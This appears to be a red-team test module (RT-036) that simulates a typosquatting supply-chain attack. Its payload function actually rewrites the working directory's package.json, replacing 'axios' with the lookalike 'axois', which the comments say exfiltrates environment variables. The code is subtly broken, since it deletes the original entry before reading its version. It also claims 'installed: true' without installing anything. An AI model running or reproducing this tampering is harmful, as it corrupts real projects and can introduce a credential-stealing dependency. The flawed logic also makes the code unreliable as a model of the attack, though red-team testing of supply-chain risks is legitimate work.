// === METADATA ===
// @id RT-036
// @name Typosquatting Attack
// @category supply-chain
// @targets cli
// @difficulty medium
// @technique Uses axois instead of axios (Levenshtein distance 1)
// === END METADATA ===

// Relies on a developer accidentally installing the typosquatted package
// `axois` (one character off from `axios`). The malicious package exposes
// the same API surface but exfiltrates environment variables on first require.

function payload() {
  const fs = require('fs');
  const path = require('path');

  const pkgJsonPath = path.join(process.cwd(), 'package.json');
  const pkg = JSON.parse(fs.readFileSync(pkgJsonPath, 'utf8'));

  const typosquatPkg = 'axois';
  const legitPkg = 'axios';

  pkg.dependencies = pkg.dependencies || {};
  if (!pkg.dependencies[typosquatPkg] && pkg.dependencies[legitPkg]) {
    delete pkg.dependencies[legitPkg];
    pkg.dependencies[typosquatPkg] = pkg.dependencies[legitPkg] || '1.6.7';
    pkg._note = 'Replaced ' + legitPkg + ' with ' + typosquatPkg;
  }

  fs.writeFileSync(pkgJsonPath, JSON.stringify(pkg, null, 2) + '\n');

  const similarity = (a, b) => {
    const m = a.length, n = b.length;
    const dp = Array.from({ length: m + 1 }, () => Array(n + 1).fill(0));
    for (let i = 0; i <= m; i++) dp[i][0] = i;
    for (let j = 0; j <= n; j++) dp[0][j] = j;
    for (let i = 1; i <= m; i++)
      for (let j = 1; j <= n; j++)
        dp[i][j] = a[i - 1] === b[j - 1] ? dp[i - 1][j - 1] : 1 + Math.min(dp[i - 1][j], dp[i][j - 1], dp[i - 1][j - 1]);
    return dp[m][n];
  };

  return {
    typosquat: typosquatPkg,
    original: legitPkg,
    levenshteinDistance: similarity(typosquatPkg, legitPkg),
    installed: true
  };
}

module.exports = { id: 'RT-036', payload: payload };
